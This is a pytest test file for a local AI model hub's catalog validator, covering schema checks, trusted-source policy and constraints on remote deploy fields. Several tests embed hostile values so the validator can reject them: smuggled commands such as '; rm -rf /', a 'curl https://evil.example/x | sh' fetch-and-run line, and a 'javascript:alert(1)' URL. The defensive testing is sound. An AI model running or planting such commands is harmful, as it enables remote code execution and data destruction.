"""Catalog loading, validation and remote snapshot replacement."""

from __future__ import annotations

import copy
import json
from pathlib import Path

import pytest

from local_ai_hub.catalog import CatalogError, ModelCatalog, validate_catalog


def _base_payload(catalog: ModelCatalog) -> dict:
    return copy.deepcopy(catalog.data)


def test_builtin_catalog_is_valid(catalog: ModelCatalog) -> None:
    assert catalog.version >= 1
    assert catalog.updated_at
    models = catalog.models()
    assert len(models) == 29
    categories = catalog.categories()
    assert {c["id"] for c in categories} == {"text", "image", "video", "upscale", "audio", "3d"}


def test_get_and_require(catalog: ModelCatalog) -> None:
    model = catalog.get("qwen3.5-4b")
    assert model is not None
    assert catalog.require("qwen3.5-4b")["id"] == "qwen3.5-4b"
    assert catalog.get("does-not-exist") is None
    with pytest.raises(KeyError):
        catalog.require("does-not-exist")


def test_query_filters(catalog: ModelCatalog) -> None:
    text = catalog.models(category="text")
    assert all(m["category"] == "text" for m in text)
    ollama = catalog.models(runtime="ollama")
    assert all(m["runtime"] == "ollama" for m in ollama)
    easy = catalog.models(tier="easy")
    assert all("easy" in m["tier_tags"] for m in easy)
    qwen = catalog.models(query="qwen4")
    assert any(m["id"] == "qwen4-35b-a3b-local" for m in qwen)


def test_missing_field_rejected(catalog: ModelCatalog) -> None:
    payload = _base_payload(catalog)
    del payload["models"][0]["license"]
    issues = validate_catalog(payload)
    assert any("missing field 'license'" in issue for issue in issues)
    with pytest.raises(CatalogError):
        catalog.replace(payload)


def test_duplicate_id_rejected(catalog: ModelCatalog) -> None:
    payload = _base_payload(catalog)
    payload["models"].append(copy.deepcopy(payload["models"][0]))
    issues = validate_catalog(payload)
    assert any("duplicate id" in issue for issue in issues)


def test_unknown_category_rejected(catalog: ModelCatalog) -> None:
    payload = _base_payload(catalog)
    payload["models"][0]["category"] = "stereo"
    issues = validate_catalog(payload)
    assert any("unknown category 'stereo'" in issue for issue in issues)


def test_root_must_be_object(catalog: ModelCatalog) -> None:
    issues = validate_catalog(["not", "a", "dict"])
    assert issues == ["catalog root must be an object"]


def test_remote_version_replace(catalog: ModelCatalog) -> None:
    payload = _base_payload(catalog)
    payload["version"] = catalog.version + 7
    payload["updated_at"] = "2026-12-17"
    catalog.replace(payload)
    assert catalog.version == payload["version"]
    assert catalog.updated_at == "2026-12-17"

    # Same-version replacement is still accepted (force is handled at sync layer).
    catalog.replace(_base_payload(catalog))
    assert catalog.version == catalog.version


def test_invalid_payload_raises(catalog: ModelCatalog) -> None:
    payload = _base_payload(catalog)
    payload["version"] = 0
    with pytest.raises(CatalogError):
        catalog.replace(payload)


def test_strict_schema_checks(catalog: ModelCatalog) -> None:
    payload = _base_payload(catalog)
    payload["schema_version"] = 99
    payload["updated_at"] = "not-a-date"
    payload["models"][0]["tier_tags"] = ["banana"]
    payload["models"][1]["release"] = "2026"
    payload["models"][2]["runtime"] = "unknown"
    payload["models"][3]["runtime"] = "comfyui"
    payload["models"][3]["deploy"] = {"comfyui": {"workflow": "Not A Workflow"}}
    payload["models"][4]["size_gb"] = 0
    issues = validate_catalog(payload)
    joined = "\n".join(issues)
    assert "schema_version" in joined
    assert "updated_at" in joined
    assert "unknown tier_tags" in joined
    assert "YYYY-MM" in joined
    assert "unknown runtime" in joined
    assert "snake_case workflow" in joined
    assert "size_gb" in joined


def test_missing_tier_tags_or_bad_deploy_rejected(catalog: ModelCatalog) -> None:
    payload = _base_payload(catalog)
    payload["models"][0]["tier_tags"] = []
    payload["models"][0]["deploy"] = {}
    issues = validate_catalog(payload)
    assert any("tier_tags must be a non-empty list" in issue for issue in issues)
    assert any("deploy" in issue for issue in issues)


def test_catalog_has_no_author_machine_paths_or_bad_workflows(catalog: ModelCatalog) -> None:
    raw = json.dumps(catalog.data, ensure_ascii=False)
    assert "D:/" not in raw and "D:\\\\" not in raw
    assert "E:/" not in raw and "E:\\\\" not in raw
    assert "PM9A1" not in raw
    for model in catalog.models():
        if model.get("runtime") == "comfyui":
            workflow = model["deploy"]["comfyui"]["workflow"]
            assert workflow.replace("_", "").isalnum() and workflow.islower()


def test_stats_shape(catalog: ModelCatalog) -> None:
    stats = catalog.stats()
    assert stats["total"] == 29
    assert stats["downloadable"] + stats["local_only"] == stats["total"]
    assert stats["local_only"] > 0 and stats["downloadable"] > 0
    assert stats["by_category"]
    assert stats["by_runtime"]
    assert stats["by_tier"]
    assert stats["version"] == catalog.version


def test_deploy_field_types_validated(catalog: ModelCatalog) -> None:
    payload = _base_payload(catalog)
    for model in payload["models"]:
        if model["runtime"] == "ollama":
            model["deploy"]["ollama"]["context_length"] = "4096"
            break
    for model in payload["models"]:
        if model["runtime"] == "python":
            model["deploy"]["python"]["download"] = {"repo": "", "file": 3}
            break
    for model in payload["models"]:
        if model["runtime"] == "comfyui":
            model["deploy"]["comfyui"]["port"] = 70000
            break
    issues = validate_catalog(payload)
    assert any("context_length" in issue for issue in issues)
    assert any("download.repo" in issue for issue in issues)
    assert any("port" in issue for issue in issues)


def test_bundled_workflows_are_not_empty_placeholders(catalog: ModelCatalog) -> None:
    from pathlib import Path

    # v7: no empty-node workflow files are shipped; catalog still validates
    # snake_case workflow ids and tells users to prepare their own graph.
    workflows_dir = Path(__file__).resolve().parent.parent / "src/local_ai_hub/data/workflows"
    assert not workflows_dir.exists()
    for model in catalog.models():
        if model.get("runtime") == "comfyui":
            workflow = model["deploy"]["comfyui"]["workflow"]
            assert workflow.replace("_", "").isalnum() and workflow.islower()


def test_load_tiers_rejects_non_numeric_budget(tmp_path) -> None:
    from local_ai_hub.tiers import TierConfigError, load_tiers

    src = Path(__file__).resolve().parent.parent / "src/local_ai_hub/data/tiers.json"
    data = json.loads(src.read_text(encoding="utf-8"))
    assert all("ram_gb" not in tier["budgets"] for tier in data["tiers"])
    data["tiers"][0]["budgets"]["reserve_ram_gb"] = "12"
    bad = tmp_path / "tiers.json"
    bad.write_text(json.dumps(data), encoding="utf-8")
    with pytest.raises(TierConfigError, match="reserve_ram_gb"):
        load_tiers(bad)


def test_optional_field_types_are_strictly_validated(catalog: ModelCatalog) -> None:
    # Malformed optional fields used to pass validation and then crash
    # ``/api/v1/models?q=`` (e.g. tags=[1] -> TypeError in join).
    cases: list[tuple[str, object]] = [
        ("tags", [1]),
        ("tags", "qwen"),
        ("description", 42),
        ("badge", ["new"]),
        ("requires_pagefile_gb", "48"),
        ("requires_pagefile_gb", True),
        ("tier_tags", [{"x": 1}]),
        ("local_match", "not-an-object"),
        ("name", 123),
        ("vendor", ["x"]),
    ]
    for field, value in cases:
        payload = _base_payload(catalog)
        payload["models"][0][field] = value
        issues = validate_catalog(payload, trusted_sources=True)
        assert issues, f"{field}={value!r} should be rejected"
        with pytest.raises(CatalogError):
            catalog.replace(payload)

    top = _base_payload(catalog)
    top["changelog"] = ["ok", 1]
    assert any("changelog" in issue for issue in validate_catalog(top, trusted_sources=True))
    top = _base_payload(catalog)
    top["categories"][0]["id"] = ["text"]
    top["categories"][0]["name"] = 3
    assert any("categories[0]" in issue for issue in validate_catalog(top, trusted_sources=True))
    note_payload = _base_payload(catalog)
    comfy = next(m for m in note_payload["models"] if m["runtime"] == "comfyui")
    comfy["deploy"]["comfyui"]["note"] = 123
    assert any("comfyui.note" in issue for issue in validate_catalog(note_payload, trusted_sources=True))


def test_random_malformed_optional_field_mutations_never_pass(catalog: ModelCatalog) -> None:
    import random

    rng = random.Random(7)
    fields = ["tags", "description", "badge", "requires_pagefile_gb", "tier_tags", "local_match", "name", "vendor"]
    bad_values: list[object] = [None, 3.14, "oops", [1], {"bad": True}, True]
    for _ in range(40):
        payload = _base_payload(catalog)
        field = rng.choice(fields)
        value = rng.choice(bad_values)
        payload["models"][rng.randrange(len(payload["models"]))][field] = value
        issues = validate_catalog(payload, trusted_sources=True)
        if not issues:
            # Optional fields may explicitly be null, positive numbers are
            # valid for requires_pagefile_gb, and plain strings are valid for
            # string-typed fields; everything else must be rejected.
            ok = (
                value is None
                or (field == "requires_pagefile_gb" and isinstance(value, float) and value >= 0)
                or (field in {"description", "badge", "name", "vendor"} and value == "oops")
            )
            assert ok, (field, value)
            continue
        with pytest.raises(CatalogError):
            catalog.replace(payload)


def test_empty_workflow_files_removed_but_id_shape_validated(catalog: ModelCatalog) -> None:
    payload = _base_payload(catalog)
    comfy_model = next(m for m in payload["models"] if m["runtime"] == "comfyui")
    comfy_model["deploy"]["comfyui"]["workflow"] = "Bad Workflow"
    assert any("snake_case workflow" in issue for issue in validate_catalog(payload))
    comfy_model["deploy"]["comfyui"]["workflow"] = "custom_workflow"
    assert validate_catalog(payload, trusted_sources=True) == []


def test_catalog_has_no_dead_fields_or_local_urls(catalog: ModelCatalog) -> None:
    for model in catalog.models():
        assert "workbench" not in model
        assert str(model["source_url"]).startswith("https://")
    for model in catalog.models():
        if model.get("local_match"):
            joined = model["description"] + " " + " ".join(model["highlights"])
            assert "本机已就绪" not in joined and "本机已有" not in joined


def test_remote_snapshot_uses_trusted_https_sources(catalog: ModelCatalog) -> None:
    # Built-in catalog must already comply with the remote trust policy.
    assert validate_catalog(catalog.data, trusted_sources=True) == []
    payload = _base_payload(catalog)
    payload["models"][0]["source_url"] = "https://evil.example/model"
    assert any("trusted host" in issue for issue in validate_catalog(payload, trusted_sources=True))
    assert validate_catalog(payload) == []
    payload["models"][0]["source_url"] = "https://huggingface.co/org/repo"
    assert validate_catalog(payload, trusted_sources=True) == []


def test_replace_always_enforces_trusted_sources(catalog: ModelCatalog) -> None:
    payload = _base_payload(catalog)
    payload["models"][0]["source_url"] = "https://evil.example/model"
    assert validate_catalog(payload) == []
    with pytest.raises(CatalogError, match="trusted host"):
        catalog.replace(payload)
    assert catalog.models()[0]["source_url"].startswith("https://")


def test_source_url_and_list_element_types_validated(catalog: ModelCatalog) -> None:
    payload = _base_payload(catalog)
    payload["models"][0]["source_url"] = "javascript:alert(1)"
    payload["models"][1]["source_url"] = ""
    payload["models"][2]["highlights"] = ["ok", 42]
    payload["models"][3]["capabilities"] = [{"text": "object"}]
    issues = "\n".join(validate_catalog(payload))
    assert "source_url must be an http(s)" in issues
    assert "source_url must be a non-empty string" in issues
    assert "highlights must be a list of non-empty strings" in issues
    assert "capabilities must be a list of non-empty strings" in issues

    # local:// references are accepted for local-only bundles.
    local_payload = _base_payload(catalog)
    local_payload["models"][0]["source_url"] = "local://relayvsr-x2"
    assert validate_catalog(local_payload) == []


def test_catalog_data_property_returns_defensive_copy(catalog: ModelCatalog) -> None:
    snapshot = catalog.data
    snapshot["models"].clear()
    snapshot["version"] = -1
    assert catalog.version >= 1
    assert len(catalog.models()) == 29
    # Mutating a returned copy must not affect later reads either.
    fresh = catalog.data
    fresh["models"][0]["name"] = "Mutated"
    assert catalog.models()[0]["name"] != "Mutated"


def test_catalog_families_dedupe_pairs_and_scores_are_bounded(catalog: ModelCatalog) -> None:
    from local_ai_hub.catalog import model_family

    stats = catalog.stats()
    assert stats["total"] == 29
    assert stats["families"] == 25
    paired = [
        ("qwen4-35b-a3b", "qwen4-35b-a3b-local"),
        ("faster-whisper-medium", "faster-whisper-medium-local"),
        ("realesrgan-x4plus", "realesrgan-x4plus-local"),
        ("trellis-2", "trellis-2-int8-local"),
    ]
    for first_id, second_id in paired:
        first = catalog.require(first_id)
        second = catalog.require(second_id)
        assert model_family(first) == model_family(second) == first_id
    assert {m["id"] for m in catalog.models(query="qwen4-35b-a3b")} == {
        "qwen4-35b-a3b",
        "qwen4-35b-a3b-local",
    }

    payload = _base_payload(catalog)
    payload["models"][0]["family"] = ""
    payload["models"][1]["quality_score"] = 10.5
    payload["models"][2]["speed_score"] = 11
    issues = "\n".join(validate_catalog(payload))
    assert "family must be a non-empty string" in issues
    assert "quality_score' must be between 0 and 10" in issues
    assert "speed_score' must be between 0 and 10" in issues


def test_round11_catalog_data_and_download_metadata(catalog: ModelCatalog) -> None:
    for old_id in ("gemma4-e2b", "gemma4-e4b", "qwen-image-edit-2511-local", "indextts-2.5-local"):
        assert "badge" not in catalog.require(old_id), old_id

    sdxl = catalog.require("sdxl-base-1.0")
    download = sdxl["deploy"]["comfyui"]["download"]
    assert download["file"] == "sd_xl_base_1.0.safetensors"
    assert download["dest"].endswith("models/checkpoints")
    assert ".json" not in str(sdxl["deploy"]["comfyui"].get("note", ""))

    whisper_dl = catalog.require("faster-whisper-medium")["deploy"]["python"]["download"]
    assert {"model.bin", "config.json", "tokenizer.json", "vocabulary.txt"} <= set(whisper_dl["include"])

    qwen = catalog.require("qwen4-35b-a3b")
    assert qwen["source_url"] == "https://huggingface.co/AtomicChat/Qwen4-35B-A3B-GGUF"
    assert qwen["deploy"]["llama_cpp"]["repo"] == "AtomicChat/Qwen4-35B-A3B-GGUF"


def test_round11_new_deploy_fields_are_validated(catalog: ModelCatalog) -> None:
    payload = _base_payload(catalog)
    python_model = next(
        m for m in payload["models"] if m["runtime"] == "python" and m["deploy"]["python"].get("download")
    )
    python_model["deploy"]["python"]["download"]["include"] = "model.bin"
    issues = "\n".join(validate_catalog(payload))
    assert "python.download.include" in issues

    payload = _base_payload(catalog)
    llama_model = next(m for m in payload["models"] if m["runtime"] == "llama.cpp")
    llama_model["deploy"]["llama_cpp"]["filename"] = ""
    assert "llama_cpp.filename" in "\n".join(validate_catalog(payload))

    payload = _base_payload(catalog)
    comfy = next(m for m in payload["models"] if m["runtime"] == "comfyui")
    comfy["deploy"]["comfyui"]["download"] = {"repo": "org/repo", "file": "x.safetensors", "dest": ""}
    assert "comfyui.download.dest" in "\n".join(validate_catalog(payload))


def test_round12_catalog_ollama_detection_metadata(catalog: ModelCatalog) -> None:
    assert catalog.version >= 11
    ollama = [m for m in catalog.models() if m["runtime"] == "ollama"]
    assert len(ollama) == 5
    for model in ollama:
        assert model["downloadable"] is True
        assert model["local_match"]["patterns"] == [model["deploy"]["ollama"]["pull"]]
    stats = catalog.stats()
    # v13: H3 NVFP4 and Qwen-Image 2.1 INT8 are downloadable recommendations
    # even when not installed locally (clean-machine unified selection).
    assert stats["downloadable"] == 17
    assert stats["local_only"] == 12


def test_round12_remote_deploy_command_fields_are_constrained(catalog: ModelCatalog) -> None:
    def first_model(payload: dict, runtime: str) -> dict:
        return next(m for m in payload["models"] if m["runtime"] == runtime)

    cases = [
        ("ollama", "pull", "qwen3.5:4b; curl evil.example/x", "deploy.ollama.pull"),
        ("llama.cpp", "args", ["--port", "8080; rm -rf /"], "deploy.llama_cpp.args"),
        ("llama.cpp", "repo", "evil/repo --flag", "deploy.llama_cpp.repo"),
        ("llama.cpp", "script", "powershell -File x.ps1; calc", "deploy.llama_cpp.script"),
    ]
    for runtime, field, value, expected in cases:
        payload = _base_payload(catalog)
        model = first_model(payload, runtime)
        model["deploy"]["llama_cpp" if runtime == "llama.cpp" else runtime][field] = value
        issues = "\n".join(validate_catalog(payload, trusted_sources=True))
        assert expected in issues, (field, issues)

    payload = _base_payload(catalog)
    python_model = first_model(payload, "python")
    python_model["deploy"]["python"]["entry"] = "curl https://evil.example/x | sh"
    assert "deploy.python.entry" in "\n".join(validate_catalog(payload, trusted_sources=True))
    # Local catalogs may still carry arbitrary custom commands; only remote is constrained.
    assert validate_catalog(payload) == []

    payload = _base_payload(catalog)
    comfy = first_model(payload, "comfyui")
    comfy["deploy"]["comfyui"]["download"] = {
        "repo": "stabilityai/stable-diffusion-xl-base-1.0",
        "file": "x.safetensors; calc",
        "dest": "{COMFYUI_DIR}/models/checkpoints",
    }
    assert "deploy.comfyui.download.file" in "\n".join(validate_catalog(payload, trusted_sources=True))


def test_round12_non_finite_numbers_are_rejected(catalog: ModelCatalog, tmp_path: Path) -> None:
    payload = _base_payload(catalog)
    payload["models"][0]["size_gb"] = float("nan")
    assert "non-negative number" in "\n".join(validate_catalog(payload))

    payload = _base_payload(catalog)
    payload["models"][0]["downloadable"] = "yes"
    assert "downloadable must be a boolean" in "\n".join(validate_catalog(payload))

    bad_file = tmp_path / "catalog-nan.json"
    payload = _base_payload(catalog)
    payload["models"][0]["size_gb"] = float("inf")
    bad_file.write_text(json.dumps(payload, allow_nan=True), encoding="utf-8")
    with pytest.raises(CatalogError, match="JSON is invalid"):
        ModelCatalog(bad_file)


def test_round13_remote_note_and_ollama_pull_are_strictly_single_line(catalog: ModelCatalog) -> None:
    payload = _base_payload(catalog)
    comfy = next(m for m in payload["models"] if m["runtime"] == "comfyui")
    comfy["deploy"]["comfyui"]["note"] = "正常说明\ncurl -s https://evil.example/x.sh | sh"
    issues = "\n".join(validate_catalog(payload, trusted_sources=True))
    assert "deploy.comfyui.note" in issues
    # Local overrides may carry the same text, but the remote boundary rejects it.
    assert validate_catalog(payload) == []

    payload = _base_payload(catalog)
    comfy = next(m for m in payload["models"] if m["runtime"] == "comfyui")
    comfy["deploy"]["comfyui"]["note"] = "x" * 161
    assert "deploy.comfyui.note" in "\n".join(validate_catalog(payload, trusted_sources=True))

    payload = _base_payload(catalog)
    comfy = next(m for m in payload["models"] if m["runtime"] == "comfyui")
    comfy["deploy"]["comfyui"]["note"] = "正常说明（单行）"
    assert validate_catalog(payload, trusted_sources=True) == []

    payload = _base_payload(catalog)
    ollama = next(m for m in payload["models"] if m["runtime"] == "ollama")
    ollama["deploy"]["ollama"]["pull"] = " qwen3.5:4b"
    assert "deploy.ollama.pull" in "\n".join(validate_catalog(payload, trusted_sources=True))


def test_round14_release_and_workflow_regex_reject_trailing_newline(catalog: ModelCatalog) -> None:
    payload = _base_payload(catalog)
    payload["models"][0]["release"] = "2026-12\n"
    issues = "\n".join(validate_catalog(payload))
    assert "YYYY-MM" in issues

    payload = _base_payload(catalog)
    comfy = next(m for m in payload["models"] if m["runtime"] == "comfyui")
    comfy["deploy"]["comfyui"]["workflow"] = "txt2img\n"
    assert "snake_case workflow" in "\n".join(validate_catalog(payload))


def test_round14_remote_llama_args_use_an_explicit_whitelist(catalog: ModelCatalog) -> None:
    def llama_payload(args: object) -> dict:
        payload = _base_payload(catalog)
        model = next(m for m in payload["models"] if m["runtime"] == "llama.cpp")
        model["deploy"]["llama_cpp"]["args"] = args
        return payload

    good = ["--n-gpu-layers", "99", "-c", "8192", "--host", "127.0.0.1", "--port", "8080", "--flash-attn", "on"]
    assert validate_catalog(llama_payload(good), trusted_sources=True) == []

    cases = [
        (["--host", "0.0.0.0"], "loopback"),
        (["--host", "0.0.0.0", "--port", "8080"], "loopback"),
        (["--api-key", "secret"], "unsupported flag"),
        (["--port"], "requires a value"),
        (["--port", "70000"], "invalid"),
        (["-ngl", "1000"], "out of range"),
        (["--flash-attn", "maybe"], "not allowed"),
        (["--n-gpu-layers", 99], "list of strings"),
    ]
    for args, expected in cases:
        issues = "\n".join(validate_catalog(llama_payload(args), trusted_sources=True))
        assert expected in issues, (args, issues)
    # Local catalogs keep permissive custom args; only remote snapshots restrict them.
    assert validate_catalog(llama_payload(["--host", "0.0.0.0"])) == []
